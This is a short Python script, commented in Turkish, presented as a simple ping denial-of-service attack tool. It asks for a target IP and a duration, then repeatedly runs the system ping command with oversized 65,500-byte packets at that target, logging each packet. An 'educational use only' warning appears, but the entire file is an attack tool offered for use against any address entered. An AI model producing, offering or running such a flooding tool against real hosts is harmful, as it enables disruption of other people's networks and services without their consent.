#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Basit Ping DoS Saldırı Aracı
Bu araç sadece eğitim amaçlıdır ve kendi ağınızda test etmek için kullanılmalıdır.
"""

import subprocess
import time
import sys
import os

def ping_dos_simple(target_ip, duration=60):
    """
    Basit ping DoS saldırısı gerçekleştirir
    
    Args:
        target_ip (str): Hedef IP adresi
        duration (int): Saldırı süresi (saniye)
    """
    print(f"[+] Hedef: {target_ip}")
    print(f"[+] Süre: {duration} saniye")
    print(f"[+] Saldırı başlatılıyor...")
    print("=" * 50)
    
    start_time = time.time()
    packet_count = 0
    
    try:
        while time.time() - start_time < duration:
            # Windows için ping komutu
            if os.name == 'nt':
                cmd = ['ping', '-n', '1', '-l', '65500', target_ip]
            else:
                # Linux/Mac için ping komutu
                cmd = ['ping', '-c', '1', '-s', '65500', target_ip]
            
            try:
                # Ping komutunu çalıştır
                result = subprocess.run(cmd, 
                                      capture_output=True, 
                                      timeout=5,
                                      text=True)
                
                packet_count += 1
                
                if result.returncode == 0:
                    print(f"[+] Paket {packet_count}: Başarılı")
                else:
                    print(f"[-] Paket {packet_count}: Başarısız")
                    
            except subprocess.TimeoutExpired:
                print(f"[-] Paket {packet_count}: Timeout")
            except Exception as e:
                print(f"[-] Paket {packet_count}: Hata - {e}")
            
            # Kısa bir bekleme
            time.sleep(0.1)
            
    except KeyboardInterrupt:
        print("\n[!] Saldırı kullanıcı tarafından durduruldu")
    
    print("=" * 50)
    print(f"[+] Saldırı tamamlandı")
    print(f"[+] Toplam gönderilen paket: {packet_count}")

def main():
    print("=" * 50)
    print("    PING DoS SALDIRI ARACI (BASIT)")
    print("=" * 50)
    print("UYARI: Bu araç sadece eğitim amaçlıdır!")
    print("Kendi ağınızda test etmek için kullanın.")
    print("=" * 50)
    
    # Hedef IP'yi al
    target_ip = input("Hedef IP adresini girin: ").strip()
    
    if not target_ip:
        print("[-] Geçersiz IP adresi!")
        return
    
    # Süreyi al
    try:
        duration = int(input("Saldırı süresini girin (saniye, varsayılan 60): ") or "60")
    except ValueError:
        duration = 60
    
    # Onay al
    confirm = input(f"\n{target_ip} adresine {duration} saniye saldırı yapmak istediğinizden emin misiniz? (y/N): ")
    
    if confirm.lower() != 'y':
        print("[-] Saldırı iptal edildi")
        return
    
    # Saldırıyı başlat
    ping_dos_simple(target_ip, duration)

if __name__ == "__main__":
    main()
